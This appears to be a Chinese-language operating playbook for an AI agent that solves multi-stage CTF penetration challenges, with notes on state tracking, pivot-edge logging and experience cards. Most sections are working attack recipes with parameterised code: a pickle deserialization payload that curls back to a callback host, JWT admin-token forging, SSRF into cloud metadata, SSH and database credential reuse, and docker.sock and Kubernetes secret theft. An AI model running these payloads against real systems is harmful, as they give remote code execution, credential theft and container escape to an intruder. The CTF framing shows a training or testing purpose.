- **触发信号**：summary 含 `[代际变更警告: 检测到 STATE.md/脚本含旧代际内网地址，请先复核当前存活主机与隧道并清理 /tmp 残留进程]`。**第一步永远是复核**：当前 gen 的入口/隧道/内网角色真实 IP 端口——`ip route; cat /proc/net/arp` + 端口探针 + 入口 curl 探针（见「有界命令纪律」节 gen>1 复核顺序），随后更新 STATE.md ①②段角色映射（旧 gen 标 `stale`）与 /tmp 清理状态（`pkill -f` 清旧地址段残留 + 删旧 pid/marker）。**严禁直接重跑硬编码旧内网 IP（易变私网段，如 172.16.0.0/12 子网）脚本**；脚本只吃 `--target`/env 注入的当前 gen 地址。
- **pivot_edges**：跨跳关系用 `update_blackboard(entry_type="fact", content="pivot_edge: <from_role>|<to_role>|<service>|<auth_ref>|<gen>|<verified>", detail="<一步可复现的证据摘要：工具输出原文/报错/指纹 byte>")` 记录边语义（如 `pivot_edge: pivot_1|internal_db|mysql|db_user|gen3|verified`）——`add_pivot_edge` 只是黑板内部方法，**非注册工具，不得当工具调用**；detail/evidence_refs 为空的 fact 默认 candidate，不作为推进依据。TTL 重建后先 `query_ledger(section="all")` + STATE.md 恢复拓扑骨架再逐边复测升 verified；**临时容器 IP 不当跨代常量**——易变地址只进 STATE.md②并标 gen，静态凭据/脚本参数进③⑤。结构化 pivot 边写入（黑板 `pivot_edges` 五元组专用 entry_type 或工具入口）待 Neon 提供（Handoff）。

## 经验回流卡规范（experience card tier provenance replay_verified hits helps hurts stale_paths fallback）
强制收尾/让渡/接手交棒时如实沉淀，不写方法论空话：① 已证伪路径与失败理由（`stale_paths`：路径+试过的参数+报错原文+排除依据）；② 可复用触发信号（防御词/报错词/banner 特征）与验证方法（哪工具哪参数一步复现）；③ 可重放脚本参数（`--target`/env 占位符——**不含真实 IP、临时端口、Flag 字面量、一次性随机串**）。ExperienceCard 侧字段：`tier="tactical"`、`provenance="post_mortem"`、`replay_verified`（本地复现过才 true）、`hits`/`helps`/`hurts`（运行时统计的命中与正负影响，不手工臆造）；`confidence` 为派生属性，勿在卡片内容中要求手工输出。落库内容应可被 `search_docs(query="<触发信号关键词>", mode="experience")` 检索命中。


## 源码 AST 索引与按需切片验证（AST index source sink slice）
- **①触发/前置**：有源码附件；仅 stdlib `ast`（RepoAudit/VulnHuntr 仅范式名，未装其 CLI/tree-sitter），禁灌整仓。
- **②真实依赖与攻击链**：`code_inspect tree` → AST 导入/路由索引 → 局部切片 → `read_lines` → `httpx` PoC。
- **③执行步骤**：先 `code_inspect search` 查路由再跑④；内部 helper 非 action 且防自省禁 import，行窗去重切片复制 binary_crypto 自包含函数。
- **④参数化PoC**（`python_exec`）：
```python
import ast,re
p="<SRC_FILE>"; src=open(p,errors="replace").read()
print("defs=",[(n.lineno,n.name) for n in ast.parse(src).body if isinstance(n,ast.FunctionDef)][:10])
ss=[r"request\.(args|json)",r"req\.(query|body)",r"\$_(GET|POST)"]
sk=[r"\b(eval|exec|system)\s*\(",r"pickle\.loads|yaml\.load"]
for i,line in enumerate(src.splitlines()):
    kind="sink" if any(re.search(x,line,re.I) for x in sk) else ("source" if any(re.search(x,line,re.I) for x in ss) else "")
    if kind: print(kind,i+1,line[:160])
# 切片复制 binary_crypto 自包含函数，禁止 import 项目包
```
- **⑤Oracle**：输入直达 Sink 且 PoC 得 `uid=` 回显/越权数据/带外命中 → 带 `detail` 记 verified `fact`。
- **⑥假阳性排除**：默认 sink 含 `format(` 易误报；窗外鉴权须 `read_lines` 核并与基线对比。
- **⑦止损**：单文件≤6 窗、每窗≤2 PoC；3 个 Sink 不可控即 `rule_out`。
- **⑧回退与恢复**：无源码转配置面；索引入 `STATE.md`，跨代重放 `stageN.py --target <TARGET>`。

## 配置与 SSH 私钥到非爆破横向（SSH key credential pivot paramiko）
- **①触发/前置**：已获首跳 shell/源码/文件读；禁写死代际 IP。
- **②真实依赖与攻击链**：`.env`/`config.yml`/`~/.ssh/` → 静态凭据/私钥 → 作用域矩阵 → `stage_ssh.py`。
- **③执行步骤**：`code_inspect` `search`（`pattern="password|id_ed25519|PRIVATE KEY"`）；key 登录用 `bash_exec`：`timeout 20 ssh -i <KEY_PATH> -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=5 <USER>@<TARGET> id`。
- **④参数化PoC**（`python_exec` 密码复测）：
```python
import sys,paramiko
a=sys.argv; g=lambda k,d="": a[a.index(k)+1] if k in a else d
c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
try:
    c.connect(g("--target","<TARGET>"),username=g("--user","<USER>"),password=g("--pass","<PASS>"),timeout=5,allow_agent=False,look_for_keys=False)
    print(c.exec_command("id;hostname",timeout=5)[1].read().decode())
except Exception as e: print("FAIL",type(e).__name__)
finally: c.close()
```
- **⑤Oracle**：`id` 出 `uid=` 且角色属本题 → 矩阵标 `ssh:ok` 并带 `detail` 记 `pivot_edge` fact。
- **⑥假阳性排除**：`AuthenticationException` 是凭据错非主机死；核 `ip addr` 防串槽。
- **⑦止损**：凭据×目标试 1 次、连败 2 对换面；遇锁定立停。
- **⑧回退与恢复**：SSH 不通转试 `pymysql`/API；`save_name="stage_ssh.py"`，跨代跑 `--target <新gen地址>`。

## 服务间认证与内部 API 令牌链（service-to-service JWT API token）
- **①触发/前置**：源码/配置暴露内部 API、自定义鉴权头或 JWT 密钥；占位 `<TARGET>`/`<TOKEN>`。
- **②真实依赖与攻击链**：源码搜 `jwt.decode`/header 校验 → 挖密钥/服务令牌 → `pyjwt` 签 `<TOKEN>` 或复用令牌 → 内部 API → 复用。
- **③执行步骤**：`code_inspect(action="search", path="<SRC_DIR>", pattern="jwt\\.decode|X-Internal|service_token")` 定 header/算法/claim；请求 `<INTERNAL_URL>`。
- **④参数化PoC**（`python_exec`）：
```python
import sys,httpx,jwt
a=sys.argv; g=lambda k,d="": a[a.index(k)+1] if k in a else d
tok=g("--token","<TOKEN>") or jwt.encode({"sub":"admin","role":"admin"},g("--secret","<JWT_SECRET>"),algorithm="HS256")
r=httpx.get(g("--target","<TARGET>").rstrip("/")+g("--path","<PATH>"),headers={"Authorization":"Bearer "+tok},timeout=8,verify=False)
print(r.status_code,r.headers.get("content-type"),r.text[:500])
```
- **⑤Oracle**：对比无 token 401/403 基线返 200、`content-type` 含 `json` 且有管理数据；新凭据入复用矩阵。
- **⑥假阳性排除**：200 但 `text/html`/登录表单 → SPA 软 200 非通过；算法白名单勿试 `alg=none`。
- **⑦止损**：修 claim 2 次仍 401/403 → `rule_out` 伪造，转读配置明文 token。
- **⑧回退与恢复**：内网 API 不可直达用 SSRF/SSH 转发；`stage_api.py` 以 `--target`/`--token` 跨代重放。

## 源码反序列化带外验证链（pickle yaml deserialization OOB PoC）
- **①触发/前置**：源码定位可控 `pickle.loads`/非 Safe `yaml.load`；用 stdlib `pickle` 与 `callback_listener`。无 `ysoserial`/JRE。
- **②真实依赖与攻击链**：反序列化入口 → `__reduce__` 命令 → base64 载荷 → 回连 `<CALLBACK>`/回显 → RCE。
- **③执行步骤**：`callback_listener(action="start", listener_id="deser")` 取 `<CALLBACK>`；传 `--url`/`--callback` 跑④后调 `callback_listener(action="poll", listener_id="deser", clear_after_poll=False)`。
- **④参数化PoC**（`python_exec`，json 键按源码换）：
```python
import sys,pickle,base64,httpx
a=sys.argv; g=lambda k,d="": a[a.index(k)+1] if k in a else d
cb=g("--callback","<CALLBACK>").rstrip("/")
class P:
    def __reduce__(self): return (__import__("os").system,("curl -s "+cb+"/rce",))
raw=base64.b64encode(pickle.dumps(P())).decode()
r=httpx.post(g("--url","<TARGET>"),json={"data":raw},timeout=10); print(r.status_code)
```
- **⑤Oracle**：`poll` 出现非自检 `/rce` 新请求（来源 IP/路径）或响应回显结果；YAML 用 `!!python/object/apply:os.system [...]` 且 Loader 非 `SafeLoader`。
- **⑥假阳性排除**：自测前用 `clear_after_poll=true` 清缓冲防误算命中；500 pickle 报错只证入口不证执行。
- **⑦止损**：换 2 种编码无回调即判无出网/被拦，禁 `sleep` 轮询。
- **⑧回退与恢复**：无出网改内带回显（写可读文件）或换 LFI 读配置；`stage_deser.py` 吃 `--url`/`--callback` 跨代重放。

## 源码 SSRF 打内部接口与元数据（SSRF source sink internal metadata non-brute）
- **①触发/前置**：源码确认用户参数进 `httpx`/`urllib` URL 抓取；内部地址由参数 `--internal` 注入 `<INTERNAL_URL>`，禁写死代际 IP。
- **②真实依赖与攻击链**：SSRF source→sink 与白名单审计 → 源码/配置找内部 URL 与令牌 → SSRF 拉内部接口/云元数据 `http://169.254.169.254/latest/meta-data/` → 凭据复用。
- **③执行步骤**：`python_exec` 跑④（传 `args=["--target","<TARGET>","--param","<PARAM>","--internal","<INTERNAL_URL>"]`）；有 host 白名单时优先配置内真实内部域名后缀，勿盲扫端口。
- **④参数化PoC**（`python_exec` code）：
```python
import sys,httpx
a=sys.argv; g=lambda k,d="": a[a.index(k)+1] if k in a else d
try:
    r=httpx.get(g("--target","<TARGET>"),params={g("--param","<PARAM>"):g("--internal","<INTERNAL_URL>")},timeout=8,verify=False)
    print(r.status_code,r.text[:800])
except Exception as e: print("ERR",type(e).__name__)
```
- **⑤Oracle**：响应含内部服务特有 JSON/版本/凭据且与外网基线 URL 响应显著不同；盲 SSRF 以 `<CALLBACK>` 收到目标侧请求为证。
- **⑥假阳性排除**：内外不可达同报错文案=假盲打；普通 GET 型 SSRF 打不了需 PUT 的 IMDSv2 token，401/404 即弃该元数据端点。
- **⑦止损**：只验源码/配置明确出现的 3 个内部 URL，无差异即停端口猜测；代码未放行 `gopher` 勿强塞。
- **⑧回退与恢复**：协议受限回源码找直连内部接口或配置凭据；`save_name="stage_ssrf.py"` 吃 `--target`/`--param`/`--internal` 跨代重放。

## 数据库凭据直读与复用矩阵（database credential pymysql redis）
- **①触发/前置**：从 `.env`/配置挖到现成 DB 口令（非爆破）；镜像无 `mysql`/`psql` CLI，用已装 `pymysql`/`psycopg2`/`redis`。
- **②真实依赖与攻击链**：配置取连接参数 → 5s 直连 → 白名单表读账号/token → 回填 SSH/API 复用矩阵。
- **③执行步骤**：`python_exec` 跑④；Postgres 换 `psycopg2.connect(host=...,connect_timeout=5)`，Redis 用 `redis.Redis(...,socket_timeout=4)` 先 `ping()`；表名仅信元数据白名单。
- **④参数化PoC**（`python_exec`）：
```python
import sys,pymysql
a=sys.argv; g=lambda k,d="": a[a.index(k)+1] if k in a else d
c=pymysql.connect(host=g("--target","<TARGET>"),user=g("--user","<USER>"),password=g("--pass","<PASS>"),database=g("--db","mysql"),connect_timeout=5)
try:
    cur=c.cursor(); cur.execute("SHOW TABLES")
    ts=[r[0] for r in cur.fetchall() if r[0].replace("_","").isalnum() and any(k in r[0] for k in ("user","config","token"))]
    for t in ts[:3]: cur.execute("SELECT * FROM `"+t+"` LIMIT 20"); print(t,cur.fetchall())
finally: c.close()
```
- **⑤Oracle**：查出账号/token 且至少一组在 SSH/API 实测成功 → 双证据落 verified `fact`。
- **⑥假阳性排除**：蜜罐假凭据未跨服务验证只标 `candidate`；空库非 Flag 库。
- **⑦止损**：一次拒绝/超时即回配置找凭据，不换字典试；单库≤3 步。
- **⑧回退与恢复**：不可直连经跳板或 SQLi 读；`stage_db.py` 吃 `--target`/`--user`/`--pass` 跨代重放。

## 容器边界与服务账号横移链（container docker.sock K8s escape）
- **①触发/前置**：容器内 RCE/SSH 后查边界；用 `AF_UNIX` 或 `curl --unix-socket`（无 docker CLI）。
- **②真实依赖与攻击链**：查 `docker.sock`、宿主挂载、`CapEff` 与 K8s SA token → 挂宿主目录起容器读宿主 → K8s secrets。
- **③执行步骤**：容器内跑④；sock 返 200 后从 `GET /images/json` 选本地镜像，`POST /containers/create`（`Binds` 挂宿主目录只读）→ `start` → `logs`；K8s 用 `curl -sk -H "Authorization: Bearer <TOKEN>" https://<K8S_API>/api/v1/namespaces/<NS>/secrets`（`<K8S_API>` 取 env `KUBERNETES_SERVICE_*`）。
- **④参数化PoC**（容器内 `python_exec`）：
```python
import os,socket
p="/var/run/docker.sock"
print(open("/proc/self/status").read().split("CapEff:")[1].strip()[:16])
if os.path.exists(p):
    s=socket.socket(socket.AF_UNIX); s.settimeout(4)
    try: s.connect(p); s.sendall(b"GET /version HTTP/1.0\r\n\r\n"); print(s.recv(1500).decode())
    except Exception as e: print("SOCK_FAIL",type(e).__name__)
    finally: s.close()
```
- **⑤Oracle**：`ApiVersion` JSON + create 201/start 204/logs 出宿主文件；或 K8s secrets 200 含 `items`。
- **⑥假阳性排除**：sock 报 `PermissionError` 不可用；403 为 RBAC 拦截非 token 无效。
- **⑦止损**：sock/secrets 返 403 即 `rule_out`，不无证据硬试内核 CVE。
- **⑧回退与恢复**：回 SSH/DB/API 凭据矩阵；步骤写 `stage_container.py`（参数化地址）入重放链。

## B-02 非爆破轮换与跨代重放恢复（B-02 rotation cross-gen recovery）
- **①触发/前置**：多 Flag 题拿前 1~2 旗后卡 403/软 404/字典无命中，或遇代际变更/TTL 重建。
- **②真实依赖与攻击链**：内置黑板/`solve_scripts`；清点缺旗前置 → 轮换配置/源码/API/SSH/DB/SSRF/反序列化/容器面 → 每面 2~3 步无证据换面 → 凭据复用。
- **③执行步骤**：`STATE.md` 记角色/标 gen 地址/稳定凭据/Flag 槽/重放命令；优先配置内 DNS 重发现；按 `manifest.json entries[].replay_order` 与自动探测 `target_url_arg`（`--base-url`→`--target`→`--url`）重放。
- **④参数化PoC**（角色 DNS 重发现，`python_exec`）：
```python
import socket,sys
names=(sys.argv[1] if len(sys.argv)>1 else "<ROLE_DNS_NAMES>").split(",")
for n in [x.strip() for x in names if x.strip()]:
    try: print(n,"->",socket.gethostbyname(n))
    except Exception as e: print(n,"UNRESOLVED")
```
- **⑤Oracle**：`update_blackboard(entry_type="fact", content="pivot_edge: <from>|<to>|<svc>|<auth>|gen<N>|verified", detail="<输出原文>")`（`detail` 非空才 verified）；重放后缺旗前进为成功。
- **⑥假阳性排除**：旧 socks 端口仍监听≠可用（或连旧 gen）→ 经 socks 探角色并比对响应指纹。
- **⑦止损**：单分支无新证据达到运行时 `solo_branch_park_sec` 即强制 Park 换面，Revive 仅由新线索触发；命中 `cross_challenge_ip_blocked`/`sleep_poll_loop_blocked`/`[代际变更警告: ...]` 按硬护栏处置禁绕过。
- **⑧回退与恢复**：隧道断重跑幂等 `pivot.sh`（`ss -tlnp` 先查后启）再跑 `stageN.py --target <当前gen地址>`；脚本不内嵌 IP 只吃 `--target`。


## cred:// 引用认证与 Capability 闭环（cred_ref cred_purpose auth_oracle）
- **触发信号**：源码/配置出现凭据；明文与哈希并存先验证明文，未测源码凭据优先于通用字典。
- **依赖核实**：四工具支持 `cred_ref/cred_purpose`；`http_client` 是唯一自动生成 verified Capability 的公共工具；`bash_exec/python_exec` 仅负责 `cred_ref` 注入与脱敏，不自动生成 verified Capability，省略 `auth_oracle`。注入变量不代表 mysql/psql CLI 已安装。
- **参数化 payload**：HTTP 用 `http_client(url="<TARGET>", cred_ref="cred://<ID>", cred_purpose="api", auth_oracle="<PROTECTED_MARK>")`；自定义字段用 `{{CRED_USER}}/{{CRED_SECRET}}`。Bash/Python 只传 `cred_ref/cred_purpose`，禁止复制明文。
- **可执行步骤**：Broker 按当前题/gen 注入；HTTP 2xx+Oracle 后做无凭据对照，非公开才晋升。真实 SSH/FTP/DB 认证成功后，用 `update_blackboard(entry_type="fact", content=..., detail=..., evidence_refs=["<当前代真实引用>"])` 留证；可另写 `pivot_edge`。
- **成功 Oracle**：真实握手/只读查询或受保护 HTTP 标记在无凭据对照消失为成功；HTTP 自动写 verified Capability，其他协议由上述 fact 留证。`pivot_edge` 只登记横向关系，状态服从真实黑板校验，调用本身不生成 verified Capability 或 verified PivotEdge。
- **失败判定**：无关命令零退出、HTTP 2xx、公开页/登录页均非认证；`cred_ref_unauthorized/expired/not_found` fail-closed，禁止改写引用或回退明文。
- **止损边界**：同引用同服务失败 ≤2 次；HTTP 空/不适用用途或无 Oracle 不生成 Capability。
- **回退路径**：回源码找其他凭据/角色，静态凭据跨代后先重新认证；无有效证据只保留 candidate，不写 verified。

## 跨代证据与角色化 PivotEdge（current_gen cross_gen_static pivot_edge evidence_refs 容器重建 口令重认证 跨代复用 会话作废 旧口令）
- **触发信号**：发现新角色、`.bash_history` 的 ssh/scp 行、跨服务凭据或容器代际变化。
- **依赖核实**：公共 `update_blackboard` 支持 `entry_type="pivot_edge"`；`observed_gen/validity_scope/verified_gen` 是内部元数据，不是公共参数。
- **参数化 payload**：必填 `content="<TO_ROLE>"`，可传 `from_role/to_role/service/cred_id/oracle/priority` 和真实 `evidence_refs=["tool:...:gen=<N>"]`。
- **可执行步骤**：从历史行提取角色而非旧 IP；重绑当前 gen 地址；用 cred:// 做真实认证；将来源角色、目标角色、服务和 Oracle 写入 PivotEdge。
- **成功 Oracle**：当前代认证返回受保护资源或 `uid=`；用 `fact` 带有效 `evidence_refs` 留证，`pivot_edge` 只登记关系，状态服从真实黑板校验，不承诺调用即 verified。
- **失败判定**：IP/路由/隧道/Cookie/当前代 Flag 证据属 current_gen，跨代失效；cross_gen_static 凭据可保留但当前代未重认证不算可用，未注册/跨作用域引用拒绝。
- **止损边界**：旧代证据最多复核 1 次；`flag_slot_already_accepted` 后来源槽位停止提交，不用新随机值或实测提交探测。
- **回退路径**：证据失效则回当前代指纹/角色采集；认证失败回源码凭据矩阵，保留恢复点，不写旧地址常量。

## 脚本 DAG 与 FlagSlot 恢复（DAG produces last_verified_gen flag_slot_already_accepted）
- **触发信号**：多阶段题需跨 CHAP/代际恢复，且已有多个 solve_scripts 或部分 Flag 已接受。
- **依赖核实**：`python_exec` 读取文件头注释并拓扑排序；DAG 是恢复元数据，不授权自动执行全部历史脚本。
- **参数化 payload**：`# @stage: recon`、`# @role: entry`、`# @requires: previous.py, capability_token`、`# @produces: entry_shell`、`# @last_verified_gen: 2`；阶段为 recon/foothold/loot/pivot/privesc/flag/custom。
- **可执行步骤**：保存角色化脚本；requires 可指脚本名或其他脚本 produces token；每代先重绑角色地址，再按 DAG 执行必要恢复阶段。
- **成功 Oracle**：排序确定、依赖已满足且各阶段重放得到原目标证据；缺失/环依赖输出 `dag_valid=false` 和 `dag_issues`，不得宣称可重放。
- **失败判定**：多生产者、重复节点、自依赖、缺失/环依赖均需诊断；非法/缺失 gen 按未知处理，不能冒充当前代验证。
- **止损边界**：仅执行缺失 Flag 所需阶段；`flag_slot_already_accepted` 后停止该来源槽位，不生成复制旧地址的 genN 脚本。
- **回退路径**：先修 DAG 或手工执行最小必要脚本；恢复失败回角色重绑/认证，不重复已成功利用和提交。
